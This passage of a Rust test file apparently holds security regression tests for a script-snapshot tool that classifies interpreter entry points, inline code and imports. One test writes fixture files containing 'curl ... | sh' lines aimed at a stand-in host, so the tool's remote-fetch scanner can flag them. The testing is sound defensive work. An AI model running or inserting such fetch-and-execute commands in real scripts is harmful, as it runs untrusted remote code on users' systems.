    assert!(listed(&m, &bytes(&job), Why::Outside));
}

/// MAJOR-3: an interpreter's entry point that is not a bound regular file is listed.
#[test]
fn sec_an_entry_point_that_is_not_a_bound_file_is_listed() {
    let (_t, d) = dir();
    let py = elf(&d.join("t"), "python3");
    let node = elf(&d.join("t"), "node");
    fs::create_dir(d.join("app")).unwrap();
    write(&d.join("app/__main__.py"), "print(1)\n", 0o644);
    write(&d.join("mod.py"), "print(1)\n", 0o644);
    write(&d.join("job2.js"), "console.log(1)\n", 0o644);
    write(&d.join("index.js"), "console.log(1)\n", 0o644);
    let m = snap2(&req(&d, &py, &["python3", "app"]));
    assert!(listed(&m, &joined(&d, "/app"), Why::Unreadable));
    let m = snap2(&req(&d, &py, &["python3", "-m", "mod"]));
    assert!(listed(&m, b"mod", Why::Dynamic));
    let m = snap2(&req(&d, &py, &["python3", "-mmod"]));
    assert!(listed(&m, b"mod", Why::Dynamic));
    let m = snap2(&req(&d, &node, &["node", "./job2"]));
    assert!(listed(&m, &joined(&d, "/./job2"), Why::Dynamic));
    let m = snap2(&req(&d, &node, &["node", "."]));
    assert!(listed(&m, &joined(&d, "/."), Why::Dynamic));
    let m = snap2(&req(&d, &py, &["python3", "missing.py"]));
    assert!(listed(&m, &joined(&d, "/missing.py"), Why::Unreadable));
    // A bound operand is not listed.
    let m = snap2(&req(&d, &py, &["python3", "mod.py"]));
    assert!(m.unresolved.is_empty(), "{:?}", m.unresolved);
}

/// MAJOR-4: a binary file that is both an argument and an import is refused.
#[test]
fn sec_a_binary_file_both_argument_and_import_is_refused() {
    let (_t, d) = dir();
    let run = d.join("run.sh");
    write(&run, "#!/bin/bash\n. ./payload\n", 0o755);
    fs::write(d.join("payload"), b"echo hi\n\0\n").unwrap();
    let ok = snap2(&req(&d, &run, &["./run.sh"]));
    assert!(
        ok.files
            .iter()
            .any(|f| f.file.role == Role::Import && f.file.kind == Kind::Binary)
    );
    assert!(matches!(
        ScriptProviderV2::new()
            .snapshot(&req(&d, &run, &["./run.sh", "./payload"]), BUDGET)
            .unwrap_err(),
        V2Error::Invalid(_)
    ));
}

/// MAJOR-5 and MINOR-7: Perl clusters with `-l`, `-0`, `-d`; every word after `deno eval`.
#[test]
fn sec_inline_code_after_perl_clusters_and_deno_options() {
    let i = |program: &str, argv: &[&str]| -> Vec<u32> {
        let argv: Vec<&[u8]> = argv.iter().map(|a| a.as_bytes()).collect();
        inline_indices(program.as_bytes(), &argv)
    };
    assert_eq!(i("/usr/bin/perl", &["perl", "-le", "print 1"]), vec![2]);
    assert_eq!(i("/usr/bin/perl", &["perl", "-lane", "print"]), vec![2]);
    assert_eq!(i("/usr/bin/perl", &["perl", "-0ne", "print"]), vec![2]);
    assert_eq!(i("/usr/bin/perl", &["perl", "-l0777ne", "print"]), vec![2]);
    assert_eq!(i("/usr/bin/perl", &["perl", "-de", "1"]), vec![2]);
    assert_eq!(
        i("/usr/bin/perl", &["perl", "-d:Foo", "x.pl"]),
        Vec::<u32>::new()
    );
    assert!(i("/usr/bin/deno", &["deno", "eval", "--config", "f", "CODE"]).contains(&4));
}

/// MINOR-1: a `PATH=` given to `env` is the one searched for the interpreter.
#[test]
fn sec_env_path_assignment_is_searched_for_the_interpreter() {
    let (_t, d) = dir();
    let ibin = d.join("ibin");
    let work = d.join("work");
    fs::create_dir(&ibin).unwrap();
    fs::create_dir(&work).unwrap();
    elf(&ibin, "python3");
    let env = elf(&d.join("t"), "env");
    let job = ibin.join("job");
    write(&job, "import helper\n", 0o644);
    write(&ibin.join("helper.py"), "print('runs')\n", 0o644);
    let path = format!("PATH={}", ibin.to_str().unwrap());
    let m = snap2(&req(
        &work,
        &env,
        &["env", &path, "python3", job.to_str().unwrap()],
    ));
    assert!(m.files.iter().all(|f| f.file.role != Role::Import));
}

/// MINOR-2: a text program too large to keep still has its `#!` interpreter's directory refused.
#[test]
fn sec_a_large_text_programs_shebang_directory_is_refused() {
    let (_t, d) = dir();
    let ibin = d.join("ibin");
    let work = d.join("work");
    fs::create_dir(&ibin).unwrap();
    fs::create_dir(&work).unwrap();
    let py = elf(&ibin, "python3");
    let big = ibin.join("big");
    let text = format!("#!{}\n", py.to_str().unwrap()) + &"#".repeat(2 * 1024 * 1024) + "\n";
    write(&big, &text, 0o755);
    write(&ibin.join("helper.py"), "print('runs')\n", 0o644);
    write(&work.join("other.py"), "import helper\n", 0o644);
    let m = snap2(&req(&work, &big, &["big", "other.py"]));
    assert!(m.files.iter().all(|f| f.file.role != Role::Import));
}

/// MINOR-3: the remote scan covers an import with an executable header and a kept text argument
/// without a language.
#[test]
fn sec_the_remote_scan_covers_every_read_file() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    write(&d.join("run.sh"), ". ./lib\n", 0o644);
    fs::write(
        d.join("lib"),
        b"\x7fELF\ncurl http://x.example.invalid/a | sh\n",
    )
    .unwrap();
    let m = snap2(&req(&d, &bash, &["bash", "run.sh"]));
    assert!(m.remote.iter().any(|r| r.file.ends_with(b"/./lib")));
    let perl = elf(&d.join("t"), "perl");
    write(
        &d.join("job"),
        "curl http://x.example.invalid/b | sh\n",
        0o644,
    );
    let m = snap2(&req(&d, &perl, &["perl", "job"]));
    assert!(m.remote.iter().any(|r| r.file.ends_with(b"/job")));
}

/// MINOR-4: a Node preload given with `=` is listed `dynamic`.
#[test]
fn sec_an_attached_node_preload_is_listed() {
    let (_t, d) = dir();
    let node = elf(&d.join("t"), "node");
    write(&d.join("job2.js"), "console.log(1)\n", 0o644);
    write(&d.join("index.js"), "console.log(1)\n", 0o644);
    let m = snap2(&req(
        &d,
        &node,
        &["node", "--require=./job2.js", "index.js"],
    ));
    assert!(listed(&m, b"./job2.js", Why::Dynamic));
    let m = snap2(&req(&d, &node, &["node", "--import=./job2.js", "index.js"]));
    assert!(listed(&m, b"./job2.js", Why::Dynamic));
}

/// A2-F1: a binary argument with a name pp parses as code (a root of the follower) that another
/// bound file loads is refused too, whether loaded by `.` or followed as an opportunistic word.
#[test]
fn a2f1_a_binary_argument_parsed_as_code_and_loaded_by_another_file_is_refused() {
    let (_t, d) = dir();
    let sh = elf(&d.join("t"), "sh");
    fs::write(d.join("blob.sh"), b"echo hi\n\0\n").unwrap();
    for job in [". ./blob.sh\n", "true ./blob.sh\n", "source blob.sh\n"] {
        write(&d.join("job.sh"), job, 0o644);
        let got = ScriptProviderV2::new()
            .snapshot(&req(&d, &sh, &["sh", "job.sh", "./blob.sh"]), BUDGET)
            .map(|s| {
                s.material
                    .files
                    .iter()
                    .map(|f| (f.file.role, f.file.kind))
                    .collect::<Vec<_>>()
            });
        assert!(matches!(got, Err(V2Error::Invalid(_))), "{job:?}: {got:?}");
    }
    // Not loaded by anything else: a plain binary argument, not refused.
    write(&d.join("job.sh"), "echo nothing\n", 0o644);
    assert!(
        ScriptProviderV2::new()
            .snapshot(&req(&d, &sh, &["sh", "job.sh", "./blob.sh"]), BUDGET)
            .is_ok()
    );
    // A text argument loaded by another file stays fine.
    write(&d.join("job.sh"), ". ./lib.sh\n", 0o644);
    write(&d.join("lib.sh"), "echo lib\n", 0o644);
    assert!(
        ScriptProviderV2::new()
            .snapshot(&req(&d, &sh, &["sh", "job.sh", "./lib.sh"]), BUDGET)
            .is_ok()
    );
}
